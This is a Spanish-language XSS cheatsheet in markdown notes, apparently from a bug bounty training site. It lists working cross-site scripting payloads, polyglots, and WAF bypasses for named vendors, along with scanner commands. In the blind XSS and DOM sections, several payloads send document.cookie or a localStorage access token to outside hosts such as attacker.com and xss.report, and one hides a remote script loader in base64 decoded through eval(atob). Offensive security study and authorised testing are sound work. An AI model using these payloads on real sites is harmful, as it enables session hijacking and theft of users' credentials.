# 🛡️ XSS Cheatsheet

## ⚡ Referencia rápida

> [!tip]+ Tips clave
> 
> - Siempre probar `<svg onload=alert(1)>` como primer vector — funciona en la mayoría de contextos.
>     
> - Si `alert()` está bloqueado en iframes cross-origin (Chrome 92+), usar `print()` como alternativa.
>     
> - Los event handlers como `onfocus` + `autofocus` **no requieren interacción del usuario**.
>     
> - Para **blind XSS**, inyectar payloads en campos vistos por admins: tickets de soporte, formularios de contacto, user-agent.
>     
> - Probar siempre payloads **sin event handlers** usando `javascript:` URI en `href`, `action` y `formaction`.
>     

## 🔤 Payloads básicos

> [!example]- Script clásico
> 
> ```html
> '"><script>alert(document.cookie)</script>
> ```

> [!example]- IMG onerror
> 
> ```html
> "><img src=1 onerror="alert('XSS')">
> ```

> [!example]- SVG onload
> 
> ```html
> <svg onload=alert(document.domain)>
> ```

> [!example]- Iframe srcdoc
> 
> ```html
> <iframe srcdoc='<script>alert(1)</script>'>
> ```

> [!example]- Input autofocus
> 
> ```html
> <input onfocus=alert(1) autofocus>
> ```

> [!example]- Details ontoggle
> 
> ```html
> <details open ontoggle=alert(1)>
> ```

> [!example]- Body onload
> 
> ```html
> <body onload=alert(1)>
> ```

> [!example]- Marquee onstart
> 
> ```html
> <marquee onstart=alert(1)>
> ```

---

## 🎯 Event handlers sin interacción

> [!example]- Autofocus universal — casi todos los elementos soportan `autofocus` en navegadores modernos
> 
> ```html
> <xss onfocus=alert(1) autofocus tabindex=1>
> ```

> [!example]- Video onerror
> 
> ```html
> <video src=x onerror=alert(1)>
> ```

> [!example]- Audio onerror
> 
> ```html
> <audio src=x onerror=alert(1)>
> ```

> [!example]- Transition event sin style — Chrome aplica `outline` por defecto a elementos focusables
> 
> ```html
> <xss style="display:block;transition:outline 1s;" ontransitionend=alert(1) id=x tabindex=1>test</xss>
> ```

> [!example]- Object data
> 
> ```html
> <object data=javascript:alert(1)>
> ```

> [!example]- SVG use con data URI
> 
> ```html
> <svg><use href="data:image/svg+xml,<svg id='x' xmlns='http://www.w3.org/2000/svg'><image href='1' onerror='alert(1)' /></svg>#x" />
> ```

---

## 🚫 Sin event handlers (`javascript:` URI)

> [!example]- Anchor href    `COMENTARIO`
> 
> ```html
> <a href=javascript:alert(1)>click
> ```

> [!example]- Form action
> 
> ```html
> <form action=javascript:alert(1)><input type=submit>
> ```

> [!example]- Button formaction
> 
> ```html
> <form><button formaction=javascript:alert(1)>click
> ```

> [!example]- Math href
> 
> ```html
> <math><brute href=javascript:alert(1)>click
> ```

> [!example]- Iframe srcdoc encoded
> 
> ```html
> <iframe srcdoc=%26lt;svg/o%26%23x6Eload%26equals;alert%26lpar;1)%26gt;>
> ```

> [!example]- SVG xlink:href
> 
> ```html
> <svg><script xlink:href=data:,alert(1)></script>
> ```

---

## 🕵️ Blind XSS

> [!danger]- Script externo (xss.report)
> 
> ```html
> "><script src=https://your.xss.report/payload></script>
> ```

> [!danger]- IMG fetch cookies
> 
> ```html
> "><img src=x onerror="fetch('https://your.xss.report/?c='+document.cookie)">
> ```

> [!danger]- Base64 eval — payload codificado en base64 dentro del atributo `id`
> 
> ```html
> "><img src=x id=dmFyIGE9ZG9jdW1lbnQuY3JlYXRlRWxlbWVudCgic2NyaXB0Iik7YS5zcmM9Ii8veHNzLnJlcG9ydC9zL004U1pUOCI7ZG9jdW1lbnQuYm9keS5hcHBlbmRDaGlsZChhKTs= onerror=eval(atob(this.id))>
> ```

> [!danger]- JS.rip callback
> 
> ```html
> "><script src="https://js.rip/l5j9hbki0b"></script>
> ```

---

## 🧩 Polyglots

> [!bug]- Polyglot universal
> 
> ```
> jaVasCript:/*-/*`/*\'`/*"/**/(/* */oNcliCk=alert() )//%%0teleD/teleD/oN/teleN/on/teleN/on/oN/teleN/teleD//on//%0e%0e%0e%0e//oN\teleN\oN\
> ```

> [!bug]- Cierre de contextos múltiple
> 
> ```html
> javascript:"/*'/*`/*--></noscript></title></textarea></style></template></noembed></script><html \" onmouseover=/*<svg/*/onload=alert()//>
> ```

> [!bug]- Escape de script y style
> 
> ```html
> '"--></style></script><script>alert(1)</script>
> ```

> [!bug]- Polyglot click/alert
> 
> ```html
> " onclick=alert(1)//<button ' onclick=alert(1)//> */ alert(1)//
> ```

> [!bug]- Multi-contexto
> 
> ```html
> javascript://'//" --></textarea></style></script></title><b onclick= alert()//>*/alert()/*
> ```

---

## 🌐 DOM XSS y técnicas avanzadas

> [!example]- postMessage innerHTML — cuando el handler usa `innerHTML` con `e.data` sin sanitizar
> 
> ```html
> <iframe src="https://target.com/" onload="this.contentWindow.postMessage('<img src=1 onerror=print()>','*')">
> ```

> [!example]- Swagger-UI DOM XSS — Swagger UI acepta `configUrl`/`url` como parámetro
> 
> ```
> ?configUrl=https://attacker.surge.sh/test.json
> ```

> [!example]- Cookie exfiltration via fetch
> 
> ```html
> <script>fetch('https://attacker.com/?c='+document.cookie)</script>
> ```


> [!example]- localStorage exfiltration
> 
> ```html
> <script>new Image().src='https://attacker.com/?t='+localStorage.getItem('access_token');</script>
> ```

> [!example]- Funciones sin paréntesis (tagged template) — Chrome 92+ bloquea `alert` en iframes cross-domain, usar `print()` como alternativa
> 
> ```js
> alert`1337`
> ```

> [!example]- Sort call sin paréntesis
> 
> ```js
> [].sort.call`${alert}1337`
> ```

---
## 🛡️ Bypass de WAF

|                   |                             |                                                                                   |
| ----------------- | --------------------------- | --------------------------------------------------------------------------------- |
| WAF               | Técnica                     | Payload                                                                           |
| Cloudflare        | HTML entities en SVG        | `<svg onload=alert(1)>`                                                           |
| Imperva Incapsula | Tab en atributo + unicode   | `"><style/onload co\u006efirm()></style>`                                         |
| Akamai            | Unicode escape en handler   | `<img src=x onerror=\u0061lert(1)>`                                               |
| ModSecurity       | Null byte insertion         | `<img src=x onerror=alert(1)%00>`                                                 |
| F5 Big IP         | onwheel event               | `<body style="height:1000px" onwheel="alert(1)">`                                 |
| Generic           | Base64 + atob con backticks | `<img src=x onerror=location=atob\`amF2YXNjcmlwdDphbGVydChkb2N1bWVudC5kb21haW4p>` |
|                   |                             |                                                                                   |
# 🧰 Herramientas — XSS

> [!note]- Dalfox — scanner XSS automatizado con soporte para blind XSS y bypass de WAF
> 
> ```bash
> dalfox url "https://target.com/?q=test" --blind https://your.xss.report
> ```

> [!note]- XSStrike — fuzzer XSS avanzado con análisis de contexto y generación de payloads
> 
> ```bash
> python3 xsstrike.py -u "https://target.com/?q=test" --crawl
> ```

> [!note]- kxss — filtra URLs con parámetros reflejados potencialmente vulnerables a XSS
> 
> ```bash
> echo "https://target.com" | gau | kxss
> ```

> [!note]- DOM Invader — extensión de Burp para detectar DOM XSS, postMessage y prototype pollution
> 
> ```
> Activar en Burp Suite > Embedded Browser > DOM Invader
> ```
## 🔗 Contenido relacionado

- [[Guía completa XSS]] — [Ver online](https://bblabs.es/academy/xss)
    
- [[Diccionario XSS]] — [Ver online](https://bblabs.es/academy/diccionario/xss)
    
- [Practicar en labs reales](https://bblabs.es/labs)



